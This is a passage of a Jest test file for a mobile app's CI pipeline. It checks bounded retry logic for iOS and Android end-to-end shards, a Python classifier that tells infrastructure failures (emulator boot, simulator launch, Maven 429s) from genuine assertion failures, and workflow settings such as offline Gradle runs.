  it('#2446 BREAK-IT: one infra-failed test next to one assertion failure is NOT retried — a mixed shard stays red', () => {
    const r = runStep(['mixed', 'passA'])
    expect([r.status, r.calls]).toEqual([65, 1])
    expect(r.out).not.toContain('INFRASTRUCTURE RETRY')
  })

  it('#2446: the partial retry is bounded — infra, infra again, never a third run — and the failure is announced', () => {
    const r = runStep(['infra', 'infra', 'passA'])
    expect([r.status, r.calls]).toEqual([65, 2])
    expect(r.out).toMatch(/::error::ios-e2e\/ui FAILED after an infrastructure retry/)
  })

  it('#2446: a retry that then fails an assertion fails the shard with that exit code', () => {
    const r = runStep(['infra', 'assert'])
    expect([r.status, r.calls]).toEqual([65, 2])
  })

  // ---- #2618: a GENUINE failure while a sibling shard of the same run passed ----
  //
  // Three merge-queue ejections in one night were real `XCTAssertTrue` failures on a
  // hosted runner with the other shards green, on PRs touching no iOS code. No
  // signature matches them, so the only evidence is the siblings -- and a regression
  // confined to one shard's tests looks identical. Hence: ONE retry of the failed
  // tests, and a second failure is genuine.

  it('#2618 BREAK-IT: a lone failing shard with a green sibling is NOT classified genuine -- its failed test is re-run once, alone', () => {
    const r = runStep(['assert', 'passA'], { siblings: ONE_GREEN })
    expect([r.status, r.calls], r.out).toEqual([0, 2])
    expect(r.argv2.filter((a) => a.startsWith('-only-testing:'))).toEqual(['-only-testing:LlamenosUITests/SomeUITests/testA'])
    expect(r.out).toMatch(/::warning title=CROSS-SHARD RETRY::ios-e2e\/ui shard 1 attempt 1 FAILED/)
    expect(r.out, 'the retried shard is never silent about passing on its second attempt').toContain('PASSED AFTER A CROSS-SHARD RETRY')
    expect(r.out, 'it must not be passed off as an infrastructure signature').not.toContain('INFRASTRUCTURE RETRY')
    expect(r.summary).toContain('cross-shard retry')
    expect(r.infraAttempts, 'attempt 1 stays on disk as evidence').toContain('XCTAssertTrue failed - expected the banner')
    expect(r.log, 'the log `report` parses says why attempt 1 was superseded').toContain('cross-shard retry')
  })

  it('#2618 BREAK-IT: a shard that fails TWICE is genuine -- one retry, never two, and the exit code is the test\'s', () => {
    const r = runStep(['assert', 'assert', 'passA'], { siblings: ONE_GREEN })
    expect([r.status, r.calls], r.out).toEqual([65, 2])
    expect(r.out).toMatch(/::error::ios-e2e\/ui FAILED after a cross-shard retry/)
    expect(r.out).toContain('reproduced, so it is genuine')
    expect(r.out).not.toContain('PASSED AFTER')
  })

  it('#2618: the one retry is shared with the infrastructure retry -- infra then assertion is two runs, never three, even with a green sibling', () => {
    const r = runStep(['infra', 'assert', 'passA'], { siblings: ONE_GREEN })
    expect([r.status, r.calls]).toEqual([65, 2])
    expect(r.out).not.toContain('CROSS-SHARD RETRY')
  })

  it('#2618: a failure whose siblings all finished red is not retried -- no evidence, today\'s behaviour', () => {
    const r = runStep(['assert', 'passA'], { siblings: ALL_RED })
    expect([r.status, r.calls]).toEqual([65, 1])
    expect(r.out).toContain('Sibling shards: none')
    expect(r.sleeps).toEqual([])
  })

  it('#2618: a sibling that was skipped or cancelled is not a pass', () => {
    const r = runStep(['assert', 'passA'], { siblings: [[0, 'completed', 'skipped'], [2, 'completed', 'cancelled'], [3, 'completed', 'failure']] })
    expect([r.status, r.calls]).toEqual([65, 1])
  })

  it('#2618: it WAITS for a sibling that has not finished, retries once one passes, and holds nothing else', () => {
    const running: Sibling[] = [[0, 'in_progress', null], [2, 'in_progress', null], [3, 'completed', 'failure']]
    const r = runStep(['assert', 'passA'], { siblings: running, laterSiblings: [[2, [[0, 'completed', 'success'], [2, 'in_progress', null], [3, 'completed', 'failure']]]] })
    expect([r.status, r.calls], r.out).toEqual([0, 2])
    const poll = stepEnv().SIBLING_POLL_SEC
    expect(r.sleeps, 'two waits for the sibling, then the retry\'s own pause').toEqual([poll, poll, '20'])
  })

  it('#2618: the wait is BOUNDED -- no sibling ever passing ends in the original failure, after exactly the budgeted polls', () => {
    const env = stepEnv()
    const r = runStep(['assert', 'passA'], { siblings: [[0, 'in_progress', null], [2, 'completed', 'failure'], [3, 'completed', 'failure']] })
    expect([r.status, r.calls]).toEqual([65, 1])
    const polls = Math.floor((Number(env.SIBLING_WAIT_MAX_MIN) * 60) / Number(env.SIBLING_POLL_SEC))
    expect(r.sleeps).toHaveLength(polls)
    expect(r.out).toContain('Sibling shards: pending')
  })

  it('#2618: it cannot wait the step into its own timeout -- the wait shrinks to the time the step has left', () => {
    // 10 min of step, 8 reserved for the retry: 2 min to wait, i.e. 4 polls at 30s -- not the 30 an unconstrained wait takes.
    const r = runStep(['assert', 'passA'], {
      siblings: [[0, 'in_progress', null], [2, 'completed', 'failure'], [3, 'completed', 'failure']],
      env: { STEP_TIMEOUT_MIN: '10', RETRY_RESERVE_MIN: '8' },
    })
    expect([r.status, r.calls]).toEqual([65, 1])
    expect(r.sleeps.length).toBeGreaterThan(0)
    expect(r.sleeps.length).toBeLessThanOrEqual(4)
  })

  it('#2618: a job list that does not contain this shard\'s own job is not trusted -- the failure stands, after a few reads', () => {
    const r = runStep(['assert', 'passA'], { rawJobs: jobList(ONE_GREEN, false) })
    expect([r.status, r.calls]).toEqual([65, 1])
    expect(r.out).toContain('unreadable')
    expect(r.sleeps, 'gives up after three unreadable answers').toHaveLength(2)
  })

  it('#2618: no token (so no read of the siblings) means no retry, and says unreadable', () => {
    const r = runStep(['assert', 'passA'], { siblings: ONE_GREEN, noToken: true })
    expect([r.status, r.calls]).toEqual([65, 1])
    expect(r.out).toContain('unreadable')
  })

  it('#2618: more failed tests than a lone flake can account for are not retried, whatever the siblings did', () => {
    const r = runStep(['many', 'passA'], { siblings: ONE_GREEN })
    expect([r.status, r.calls]).toEqual([65, 1])
    expect(r.out).toContain('4 tests failed, more than the 3')
  })

  it('#2618: the log `report` parses after a cross-shard retry holds the FINAL results -- no leftover failure', () => {
    const r = runStep(['infra', 'passA'], { keepLog: true, siblings: ONE_GREEN })
    expect(r.report?.stdout).toContain('2 test cases')
    const x = runStep(['assert', 'passA'], { keepLog: true, siblings: ONE_GREEN })
    expect(x.report?.status, `${x.report?.stdout}${x.report?.stderr}`).toBe(0)
    expect(x.report?.stdout).not.toMatch(/failed: \*\*1/)
  })

  it('#2618: the step\'s bounds are consistent with its timeout, and the token it reads siblings with is granted', () => {
    const yml = readFileSync(join(process.cwd(), '.github', 'workflows', 'ios-e2e.yml'), 'utf8')
    const at = yml.indexOf(`- name: ${STEP_NAME}`)
    expect(yml.slice(at, at + 200)).toContain(`timeout-minutes: ${stepEnv().STEP_TIMEOUT_MIN}`)
    // Without `actions: read` on the shard job AND on ci.yml's caller, the sibling read 403s, every failure stands as
    // before, and nothing says the defence is switched off (#2618).
    const ui = yml.slice(yml.indexOf('\n  ui:\n'), yml.indexOf('\n    strategy:', yml.indexOf('\n  ui:\n')))
    expect(ui).toMatch(/permissions:\n\s+contents: read\n(?:\s+#.*\n)+\s+actions: read/)
    const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
    const caller = ci.slice(ci.indexOf('\n  ios-e2e:\n'), ci.indexOf('uses: ./.github/workflows/ios-e2e.yml'))
    expect(caller).toMatch(/permissions:\n\s+contents: read\n(?:\s+#.*\n)+\s+actions: read/)
  })
})

/**
 * #2446: the classifier itself. It is the only thing standing between a retry and
 * a masked regression, so each infrastructure signature is shown to fire and each
 * lookalike that is NOT infrastructure is shown not to.
 */
describe('rail: classify-infra-failure.py retries infrastructure signatures and nothing else (#2446)', () => {
  const SCRIPT = join(process.cwd(), '.github', 'scripts', 'classify-infra-failure.py')
  const T = (name: string) => `Test Case '-[LlamenosUITests.SomeUITests ${name}]'`
  const fail = (name: string, msg: string | null) => [
    `${T(name)} started.`,
    ...(msg === null ? [] : [`/src/SomeUITests.swift:42: error: -[LlamenosUITests.SomeUITests ${name}] : ${msg}`]),
    `${T(name)} failed (3.0 seconds).`,
  ]
  const ok = (name: string) => [`${T(name)} started.`, `${T(name)} passed (1.0 seconds).`]
  const LAUNCH = 'Failed to get launch progress for <XCUIApplicationImpl: 0x1 org.llamenos.hotline>: Simulator device failed to launch'
  const SNAP = 'Failed to get matching snapshots: Timed out while evaluating UI query.'

  function run(args: string[]) {
    const r = spawnSync('python3', [SCRIPT, ...args], { encoding: 'utf8' })
    expect(r.status, r.stderr).toBe(0)
    return Object.fromEntries(r.stdout.split('\n').filter(Boolean).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)])) as Record<string, string>
  }
  function ios(lines: string[]) {
    const dir = mkdtempSync(join(tmpdir(), 'classify-ios-'))
    try {
      writeFileSync(join(dir, 'x.log'), lines.join('\n') + '\n')
      return run(['ios', join(dir, 'x.log')])
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  }
  const failing = (...names: string[]) => ['Failing tests:', ...names.map((n) => `\tSomeUITests.${n}()`), '', '** TEST EXECUTE FAILED **']

  it.each([
    ['launch progress', LAUNCH, 'launch-progress'],
    ['snapshot timeout', SNAP, 'ui-snapshot-timeout'],
  ])('iOS: a contiguous block of tests failing only with "%s" is infrastructure', (_n, msg, sig) => {
    const v = ios([...ok('testOk'), ...fail('testA', msg), ...fail('testB', msg), ...failing('testA', 'testB')])
    expect(v).toMatchObject({ kind: 'infra-partial', signatures: sig })
    expect(v.retest).toBe('LlamenosUITests/SomeUITests/testA LlamenosUITests/SomeUITests/testB')
  })

  it('iOS: a log with no Test Case line at all is the zero-tests case', () => {
    expect(ios(['xctrunner unknown to FrontBoard', '** TEST EXECUTE FAILED **']).kind).toBe('zero-tests')
  })

  it.each([
    ['an assertion', fail('testA', 'XCTAssertTrue failed - expected the banner'), failing('testA')],
    ['an infra test AND an assertion', [...fail('testA', LAUNCH), ...fail('testB', 'XCTAssertEqual failed: ("a") is not equal to ("b")')], failing('testA', 'testB')],
    ['one test with an infra message AND an assertion message', [`${T('testA')} started.`,
      `<unknown>:0: error: -[LlamenosUITests.SomeUITests testA] : ${LAUNCH}`,
      '/src/S.swift:9: error: -[LlamenosUITests.SomeUITests testA] : XCTAssertTrue failed', `${T('testA')} failed (1.0 seconds).`], failing('testA')],
    ['a failure with no recorded issue', fail('testA', null), failing('testA')],
    ['the signature quoted INSIDE an assertion message', fail('testA', `XCTAssertTrue failed - saw "${LAUNCH}"`), failing('testA')],
    ['a test killed by the execution time allowance', [`${T('testA')} started.`, `${T('testA')} exceeded execution time allowance in test run`, `<unknown>:0: error: -[LlamenosUITests.SomeUITests testA] : ${LAUNCH}`, `${T('testA')} failed (300.0 seconds).`], failing('testA')],
    ['a test that started and never finished (crash)', [`${T('testA')} started.`], ['** TEST EXECUTE FAILED **']],
    ['a Failing tests list naming a test we did not see fail', fail('testA', LAUNCH), failing('testA', 'testGhost')],
    ['a non-zero exit with no failed test', ok('testOk'), ['** TEST EXECUTE FAILED **']],
  ])('iOS BREAK-IT: %s is NOT infrastructure — no retry', (_n, body, trailer) => {
    const v = ios([...body, ...trailer])
    expect(v.kind, v.detail).toBe('genuine')
    expect(v.retest).toBe('')
  })

  describe('iOS: failed= names the failed tests only when every one of them is accounted for (#2618)', () => {
    const ASSERT = 'XCTAssertTrue failed - expected the banner'
    it('an assertion failure is genuine AND names its failed test', () => {
      const v = ios([...ok('testOk'), ...fail('testA', ASSERT), ...failing('testA')])
      expect(v.kind).toBe('genuine')
      expect(v.failed).toBe('LlamenosUITests/SomeUITests/testA')
    })
    it('a test killed by the execution allowance is still named -- the hardware-timing case', () => {
      const v = ios([`${T('testA')} started.`, `${T('testA')} exceeded execution time allowance in test run`, `${T('testA')} failed (313.0 seconds).`, ...failing('testA')])
      expect(v).toMatchObject({ kind: 'genuine', failed: 'LlamenosUITests/SomeUITests/testA' })
    })
    it.each([
      ['a test that started and never finished', [`${T('testA')} started.`, ...fail('testB', ASSERT)], failing('testB')],
      ['a Failing tests list naming a test we did not see fail', fail('testA', ASSERT), failing('testA', 'testGhost')],
      ['a non-zero exit with no failed test', ok('testOk'), ['** TEST EXECUTE FAILED **']],
    ])('BREAK-IT: %s names NOTHING, so there is nothing safe to re-run', (_n, body, trailer) => {
      const v = ios([...body, ...trailer])
      expect(v.kind).toBe('genuine')
      expect(v.failed).toBe('')
    })
    it('an infrastructure verdict is unchanged: it names retest, not failed', () => {
      const v = ios([...fail('testA', LAUNCH), ...failing('testA')])
      expect(v).toMatchObject({ kind: 'infra-partial', failed: '' })
    })
  })

  describe('siblings (#2618)', () => {
    let server: ChildProcess | undefined
    let dir = ''
    let url = ''
    beforeAll(async () => {
      dir = realpathSync(mkdtempSync(join(tmpdir(), 'classify-sib-')))
      mkdirSync(join(dir, 'repos', 'o', 'r', 'actions', 'runs', '9', 'attempts', '1'), { recursive: true })
      server = spawn('python3', ['-I', '-u', '-m', 'http.server', '0', '--bind', '127.0.0.1', '--directory', dir], { stdio: ['ignore', 'pipe', 'ignore'] })
      url = await new Promise<string>((resolve) => {
        server?.stdout?.on('data', (d: Buffer) => { const m = /port (\d+)/.exec(d.toString()); if (m) resolve(`http://127.0.0.1:${m[1]}`) })
      })
    })
    afterAll(() => { server?.kill(); rmSync(dir, { recursive: true, force: true }) })

    const job = (n: number | string, status: string, conclusion: string | null, prefix = 'ios-e2e / ') => ({ name: `${prefix}ui (${n})`, status, conclusion })
    function siblings(shard: string, jobs: unknown[]) {
      writeFileSync(join(dir, 'repos', 'o', 'r', 'actions', 'runs', '9', 'attempts', '1', 'jobs'), JSON.stringify({ jobs }))
      const r = spawnSync('python3', [SCRIPT, 'siblings', shard], {
        encoding: 'utf8',
        env: { PATH: process.env.PATH ?? '', GITHUB_API_URL: url, GITHUB_REPOSITORY: 'o/r', GITHUB_RUN_ID: '9', GITHUB_RUN_ATTEMPT: '1', GITHUB_TOKEN: 't', no_proxy: '127.0.0.1' },
      })
      expect(r.status, r.stderr).toBe(0)
      return Object.fromEntries(r.stdout.split('\n').filter(Boolean).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)])) as Record<string, string>
    }

    it('passed: any one finished-success sibling, whatever the others did', () => {
      expect(siblings('1', [job(0, 'completed', 'failure'), job(1, 'in_progress', null), job(2, 'completed', 'success'), job(3, 'in_progress', null)]))
        .toMatchObject({ sibling_state: 'passed', siblings: '0:failure 2:success 3:in_progress' })
    })
    it('this shard\'s own conclusion is never evidence about itself', () => {
      expect(siblings('1', [job(1, 'completed', 'success'), job(0, 'completed', 'failure')]).sibling_state).toBe('none')
    })
    it('the same name without the caller prefix (a direct dispatch or the nightly) is read too', () => {
      expect(siblings('1', [job(1, 'in_progress', null, ''), job(0, 'completed', 'success', '')]).sibling_state).toBe('passed')
    })
    it('pending: nothing has passed but something is still running', () => {
      expect(siblings('1', [job(1, 'in_progress', null), job(0, 'completed', 'failure'), job(2, 'queued', null)]).sibling_state).toBe('pending')
    })
    it.each([['skipped'], ['cancelled'], ['failure'], ['timed_out']])('none: a sibling that finished %s is not a pass', (c) => {
      expect(siblings('1', [job(1, 'in_progress', null), job(0, 'completed', c)]).sibling_state).toBe('none')
    })
    it('none: a run with no other shard at all', () => {
      expect(siblings('1', [job(1, 'in_progress', null)])).toMatchObject({ sibling_state: 'none', siblings: '(no siblings)' })
    })
    it('unreadable: a listing without this shard\'s own job is not trusted', () => {
      expect(siblings('1', [job(0, 'completed', 'success')]).sibling_state).toBe('unreadable')
    })
    it('other jobs that merely look similar are not shards', () => {
      expect(siblings('1', [job(1, 'in_progress', null), { name: 'android-e2e (0)', status: 'completed', conclusion: 'success' }, { name: 'ios-e2e / build (mac)', status: 'completed', conclusion: 'success' }]).sibling_state).toBe('none')
    })
    it('an unreachable API is unreadable, never passed', () => {
      const r = spawnSync('python3', [SCRIPT, 'siblings', '1'], {
        encoding: 'utf8',
        env: { PATH: process.env.PATH ?? '', GITHUB_API_URL: 'http://127.0.0.1:9', GITHUB_REPOSITORY: 'o/r', GITHUB_RUN_ID: '9', GITHUB_RUN_ATTEMPT: '1', GITHUB_TOKEN: 't', no_proxy: '127.0.0.1' },
      })
      expect(r.stdout).toContain('sibling_state=unreadable')
    })
  })

  describe('Android', () => {
    // Verbatim from the failed shard of run 42802239979 (#2657): the text the test helper
    // and the M1 probe produce when the emulator booted with no default route.
    const CONNECT = 'java.net.ConnectException: Failed to connect to /10.0.2.2:3000'
    const FRAMES = 'at com.android.okhttp.internal.io.RealConnection.connectSocket(RealConnection.java:147)\nat com.android.okhttp.internal.io.RealConnection.connect(RealConnection.java:116)'
    const wrapped = (cause: string) => `java.lang.AssertionError: createTestHub FAILED after 3 attempts (hubUrl=http://10.0.2.2:3000): ${cause.split(': ').slice(1).join(': ')}\nat org.llamenos.hotline.steps.ScenarioHooks.createScenarioHub(ScenarioHooks.kt:119)\nCaused by: ${cause}\n${FRAMES}`
    const xmlOf = (...bodies: string[]) => `<?xml version='1.0' encoding='UTF-8' ?>\n<testsuites tests="${bodies.length}" failures="${bodies.length}"><testsuite name=".Admin Sidebar Navigation">${bodies.map((b, i) => `<testcase name="t${i}" classname=".x"><failure>${b}</failure></testcase>`).join('')}</testsuite></testsuites>`
    const probeReport = (name: string, cause: string) => `\norg.llamenos.hotline.discovery.M1CapabilityProbe:\nError in ${name}(org.llamenos.hotline.discovery.M1CapabilityProbe):\n${cause}\n\t${FRAMES.split('\n')[0]}\n\nTime: 0.096\nThere was 1 failure:\n1) ${name}(org.llamenos.hotline.discovery.M1CapabilityProbe)\n${cause}\n\nFAILURES!!!\nTests run: 1,  Failures: 1\n`
    const PROBE_PASS = '\norg.llamenos.hotline.discovery.M1CapabilityProbe:\n\nTime: 1.2\n\nOK (1 test)\n\n'
    const NO_ROUTE = '11-10 11:02:18.068 E/netd    (  328): Error adding route 0.0.0.0/0 -> 10.0.2.2 wlan0 to table 1016: Network is unreachable'
    const SHARD_LOG = `${'\n'}.Admin Sidebar Navigation > t0[emulator-5554 - 14] FAILED\n\t${CONNECT}\n> Task :app:connectedDebugAndroidTest FAILED\n> Task :app:m1ProbeGate\nM1 probe FAIL auth\n\n> There were failing tests. See the report at: file:///x\n`

    function android(opts: { marker: boolean; log?: string; xml?: string; probe?: Record<string, string>; logcat?: string; backend?: 'up' | 'down' | null }) {
      const dir = mkdtempSync(join(tmpdir(), 'classify-and-'))
      try {
        const results = join(dir, 'androidTest-results')
        mkdirSync(results)
        if (opts.xml !== undefined) writeFileSync(join(results, 'TEST-x.xml'), opts.xml)
        const marker = join(dir, 'started')
        if (opts.marker) writeFileSync(marker, '')
        const log = join(dir, 'gradle.log')
        if (opts.log !== undefined) writeFileSync(log, opts.log)
        const extra: string[] = []
        if (opts.probe !== undefined) {
          const probeDir = join(dir, 'm1-probe')
          mkdirSync(probeDir)
          for (const [name, text] of Object.entries(opts.probe)) writeFileSync(join(probeDir, `${name}.instrument.txt`), text)
          extra.push('--probe-dir', probeDir)
        }
        if (opts.logcat !== undefined) {
          writeFileSync(join(dir, 'logcat.txt'), opts.logcat)
          extra.push('--logcat', join(dir, 'logcat.txt'))
        }
        if (opts.backend) extra.push('--host-backend', opts.backend)
        return run(['android', opts.log === undefined ? '-' : log, marker, results, ...extra])
      } finally {
        rmSync(dir, { recursive: true, force: true })
      }
    }
    const GENUINE_FAILURE = 'CmsCaseManagement > create a case[Pixel_5(AVD) - 14] FAILED\n  java.lang.AssertionError: expected 1 was 0\nThere were failing tests. See the results at: file:///x\n'

    it('the test script never starting (emulator did not boot) is infrastructure', () => {
      expect(android({ marker: false })).toMatchObject({ kind: 'script-never-started', signatures: 'emulator-did-not-boot' })
    })

    it.each([
      ["adb: device 'emulator-5554' not found", 'adb-device-not-found'],
      ['Timeout waiting for emulator to boot.', 'emulator-boot-timeout'],
      ['FATAL        | Your device does not have enough disk space to run avd: `test`.', 'emulator-no-disk-space'],
    ])('a started run whose Gradle output carries %s and no failing test is infrastructure', (line, sig) => {
      const v = android({ marker: true, log: `> Task :app:connectedDebugAndroidTest FAILED\n${line}\n` })
      expect(v).toMatchObject({ kind: 'infra' })
      expect(v.signatures).toContain(sig)
    })

    it.each([
      ['a failing scenario in the Gradle output, even alongside an adb line', { marker: true, log: `${GENUINE_FAILURE}adb: device 'emulator-5554' not found\n` }],
      ['a failing testcase in the JUnit XML, even with an infra line', { marker: true, log: "adb: device 'emulator-5554' not found\n", xml: '<testsuite><testcase name="a"><failure message="boom"/></testcase></testsuite>' }],
    ])('BREAK-IT: %s is NOT infrastructure — no retry', (_n, opts) => {
      const v = android(opts)
      expect(v.kind, v.detail).toBe('genuine')
    })

    // #2969 (c): neither a failing test nor an infrastructure signature. Still fails the job and is still
    // not retried, but `genuine` is a verdict about TESTS and none failed, so it is not available here.
    it('#2969: a Gradle failure with no failing test and no infrastructure signature is `build-failure` — not retried, never `genuine`', () => {
      const v = android({ marker: true, log: '> Task :app:connectedDebugAndroidTest FAILED\nExecution failed for task\n' })
      expect(v).toMatchObject({ kind: 'build-failure', signatures: '' })
      expect(v.detail).toContain('Not retried')
    })

    it('#2969: the workflow retries only `script-never-started` and `infra`, so `build-failure` fails the job like `genuine`', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const at = ci.indexOf('id: e2e-classify')
      const sw = ci.slice(ci.indexOf('case "$kind" in', at), ci.indexOf('esac', at))
      expect(sw).toMatch(/script-never-started\|infra\)\n\s+echo "retry=true"/)
      expect(sw).toMatch(/\*\)\n\s+echo "retry=false"[\s\S]*exit 1/)
    })

    // Run 43823933518, android-e2e (0): Maven Central throttled dependency
    // resolution, no test ever ran, and the classifier called it genuine.
    const repoRefused = (status: string) => `> Task :app:checkDebugDuplicateClasses FAILED

FAILURE: Build failed with an exception.

* What went wrong:
Execution failed for task ':app:checkDebugDuplicateClasses'.
> Could not resolve all files for configuration ':app:debugRuntimeClasspath'.
   > Failed to transform kotlin-parcelize-runtime-1.9.22.jar (org.jetbrains.kotlin:kotlin-parcelize-runtime:1.9.22) to match attributes {artifactType=enumerated-runtime-classes}.
      > Could not download kotlin-parcelize-runtime-1.9.22.jar (org.jetbrains.kotlin:kotlin-parcelize-runtime:1.9.22): Repository MavenRepo is disabled due to earlier error below:
         > Could not download org.jetbrains.kotlin.plugin.compose.gradle.plugin-2.3.0.jar (org.jetbrains.kotlin.plugin.compose:org.jetbrains.kotlin.plugin.compose.gradle.plugin:2.3.0)
            > Could not get resource 'https://repo.maven.apache.org/maven2/org/jetbrains/kotlin/plugin/compose/org.jetbrains.kotlin.plugin.compose.gradle.plugin/2.3.0/org.jetbrains.kotlin.plugin.compose.gradle.plugin-2.3.0.jar'.
               > Could not HEAD 'https://repo.maven.apache.org/maven2/org/jetbrains/kotlin/plugin/compose/org.jetbrains.kotlin.plugin.compose.gradle.plugin/2.3.0/org.jetbrains.kotlin.plugin.compose.gradle.plugin-2.3.0.jar'. ${status}
> There are 4 more failures with identical causes.

BUILD FAILED in 39s
`

    it.each([
      ['Received status code 429 from server: Too Many Requests'],
      ['Received status code 503 from server: Service Unavailable'],
      ['Received status code 502 from server: Bad Gateway'],
    ])('a dependency repository answering "%s" while Gradle resolves, with no failing test, is infrastructure', (status) => {
      const v = android({ marker: true, log: repoRefused(status) })
      expect(v).toMatchObject({ kind: 'infra' })
      expect(v.signatures).toContain('dependency-resolution')
    })

    // A 404 / 403 from a registry used to stay `genuine` ("a bad version bump is the build's fault"). Gradle words
    // an unreachable registry as "Could not find" too (#2969), and gradle-retry.sh already retries both, so the
    // classifier now agrees: ONE retry, bounded, and a bad version fails the second attempt as well.
    it.each([
      ['a 404 from the registry', 'Received status code 404 from server: Not Found'],
      ['a 403 from the registry', 'Received status code 403 from server: Forbidden'],
    ])('#2969: %s with no failing test is retried once, like gradle-retry.sh', (_n, status) => {
      expect(android({ marker: true, log: repoRefused(status) })).toMatchObject({ kind: 'infra', signatures: 'dependency-resolution' })
    })

    it('BREAK-IT: a repository 429 alongside a failing scenario is NOT infrastructure — a test result wins over a transport line', () => {
      const v = android({ marker: true, log: `${repoRefused('Received status code 429 from server: Too Many Requests')}${GENUINE_FAILURE}` })
      expect(v.kind, v.detail).toBe('genuine')
    })

    it('a 429 the code under test reported, not Gradle\'s resolver, is not a resolution failure', () => {
      const v = android({ marker: true, log: '> Task :app:connectedDebugAndroidTest FAILED\nHTTP 429 Too Many Requests from /api/calls\n' })
      expect(v.kind, v.detail).toBe('build-failure')
    })

    // ── #2969: the two shards of the two ejected groups, VERBATIM from their uploaded gradle-e2e.log. Same
    // artifact, same task, same configuration; the registry answered 429 for one and went quiet for the other,
    // so Gradle worded them differently, and the classifier answered `infra` for one and `genuine` for the other.
    const UTP = ":app:_internal-unified-test-platform-android-test-plugin-host-additional-test-output"
    const utpLog = (cause: string) => `> Task :app:connectedDebugAndroidTest FAILED

> Task :app:m1ProbeGate
M1 probe PASS logout
M1 probe PASS auth
M1 probe gate: all 6 required flows pass

FAILURE: Build failed with an exception.

* What went wrong:
Execution failed for task ':app:connectedDebugAndroidTest'.
> Could not resolve all files for configuration '${UTP}'.
${cause}
`
    const UTP_429 = `   > Could not resolve com.google.protobuf:protobuf-java:4.28.3.
     Required by:
         project ':app' > com.android.tools.utp:android-test-plugin-host-additional-test-output:32.1.0
      > Could not resolve com.google.protobuf:protobuf-java:4.28.3.
         > Could not get resource 'https://repo.maven.apache.org/maven2/com/google/protobuf/protobuf-java/4.28.3/protobuf-java-4.28.3.pom'.
            > Could not GET 'https://repo.maven.apache.org/maven2/com/google/protobuf/protobuf-java/4.28.3/protobuf-java-4.28.3.pom'. Received status code 429 from server: Too Many Requests`
    const UTP_NOT_FOUND = `   > Could not find com.google.protobuf:protobuf-java:4.28.3.
     Searched in the following locations:
       - https://dl.google.com/dl/android/maven2/com/google/protobuf/protobuf-java/4.28.3/protobuf-java-4.28.3.pom
       - https://repo.maven.apache.org/maven2/com/google/protobuf/protobuf-java/4.28.3/protobuf-java-4.28.3.pom
     Required by:
         project ':app' > com.android.tools.utp:android-test-plugin-host-additional-test-output:32.1.0`

    it.each([
      ['run 45226563795 shard 2 (status 429)', UTP_429],
      ['run 45241487811 shard 1 (Could not find)', UTP_NOT_FOUND],
    ])('#2969 (a): the captured %s is infrastructure — ONE verdict for the same defect', (_n, cause) => {
      const v = android({ marker: true, log: utpLog(cause) })
      expect(v, v.detail).toMatchObject({ kind: 'infra', signatures: 'dependency-resolution' })
    })

    // #2969 (b): the half that matters more. A real failing scenario whose own output carries the very text a
    // transport failure would — it must still be `genuine`, or the queue retries every red suite.
    it('#2969 (b) BREAK-IT: a real failing test is `genuine` even when its output also says "Could not find" and "Connection refused"', () => {
      const log = `${GENUINE_FAILURE}${utpLog(UTP_NOT_FOUND)}Caused by: java.net.ConnectException: Connection refused\n`
      const xml = '<testsuite><testcase name="a"><failure message="boom">java.lang.AssertionError: expected 1 was 0</failure></testcase></testsuite>'
      for (const withXml of [undefined, xml]) {
        const v = android({ marker: true, log, xml: withXml })
        expect(v.kind, v.detail).toBe('genuine')
      }
    })

    it('#2969 (b) BREAK-IT: a failing probe flow is not hidden by a resolution error in the same log', () => {
      const log = `${utpLog(UTP_429)}M1 probe FAIL auth\n`
      const v = android({ marker: true, log, probe: { auth: probeReport('auth', 'java.lang.AssertionError: probe saw 500') } })
      expect(v.kind, v.detail).toBe('genuine')
    })

    it('#2969: the classifier reads the SAME pattern files as gradle-retry.sh and keeps no copy of them', () => {
      const src = readFileSync(SCRIPT, 'utf8')
      expect(src).toContain('gradle-resolution.patterns')
      expect(src).toContain('gradle-test-failure.patterns')
      expect(src).not.toMatch(/re\.compile\([^)]*Could not/)
    })

    // #2969: this used to exempt `connectedDebugAndroidTest` ("the shard retry owns it"). That exemption WAS the
    // defect: the one unwrapped invocation was the one with a dependency set of its own. There is no exemption now.
    it('#2870/#2969: every Gradle invocation in a workflow goes through gradle-retry.sh — the emulator run included', () => {
      const wfDir = join(process.cwd(), '.github', 'workflows')
      const bare: string[] = []
      for (const f of readdirSync(wfDir).filter((n) => n.endsWith('.yml'))) {
        readFileSync(join(wfDir, f), 'utf8').split('\n').forEach((l, i) => {
          if (l.trim().startsWith('#') || !/\.\/gradlew\b/.test(l)) return
          bare.push(`${f}:${i + 1}: ${l.trim()}`)
        })
      }
      expect(bare).toEqual([])
    })

    it('#2969: the script the emulator action runs calls connectedDebugAndroidTest through gradle-retry.sh', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const job = ci.slice(ci.indexOf('\n  android-e2e:'), ci.indexOf('\n  e2e:', ci.indexOf('\n  android-e2e:')))
      const calls = job.split('\n').filter((l) => !l.trim().startsWith('#') && l.includes('connectedDebugAndroidTest'))
      expect(calls).toHaveLength(1)
      expect(calls[0]).toContain('bash ../../scripts/ci/gradle-retry.sh connectedDebugAndroidTest')
    })

    // #2971: Maven Central 429s the hosted runners' shared egress address, and a retry cannot clear a per-IP
    // throttle. The emulator step therefore must not be ABLE to ask: --offline, one attempt, and a check before boot.
    it('#2971: the emulator run is --offline with a single attempt', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
      const job = ci.slice(ci.indexOf('\n  android-e2e:'), ci.indexOf('\n  e2e:', ci.indexOf('\n  android-e2e:')))
      const calls = job.split('\n').filter((l) => !l.trim().startsWith('#') && l.includes('connectedDebugAndroidTest'))
      expect(calls).toHaveLength(1)
      expect(calls[0]).toContain('GRADLE_RETRY_ATTEMPTS=1')
      expect(calls[0]).toContain('--offline')
      expect(calls[0]).not.toContain('--refresh-dependencies')
    })

    it('#2971: android-e2e proves the cache covers the emulator step before the emulator boots, on the retry too', () => {
      const ci = readFileSync(join(process.cwd(), '.github', 'workflows', 'ci.yml'), 'utf8')
